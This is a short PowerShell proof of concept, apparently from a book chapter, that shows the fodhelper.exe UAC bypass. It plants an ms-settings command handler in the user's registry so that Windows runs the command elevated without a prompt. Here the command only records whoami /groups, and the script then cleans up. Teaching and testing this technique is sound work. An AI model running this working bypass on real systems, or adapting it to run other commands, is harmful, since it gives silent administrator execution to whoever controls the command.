# Chapter 24: does UAC stop a program that already runs as an
# administrator's ordinary half? fodhelper.exe elevates itself without
# asking, and reads a setting from the user's own part of the
# registry. The command here only writes the output of whoami /groups.
$key = 'HKCU:\Software\Classes\ms-settings'
$out = "$env:USERPROFILE\uac-proof.txt"
New-Item "$key\Shell\Open\command" -Force | Out-Null
Set-ItemProperty "$key\Shell\Open\command" '(default)' `
    "cmd.exe /c whoami /groups > `"$out`""
Set-ItemProperty "$key\Shell\Open\command" DelegateExecute ''
Start-Process C:\Windows\System32\fodhelper.exe
Start-Sleep 5
Remove-Item $key -Recurse -Force
if (Test-Path $out) { 'elevated, without a prompt' } else { 'no proof' }
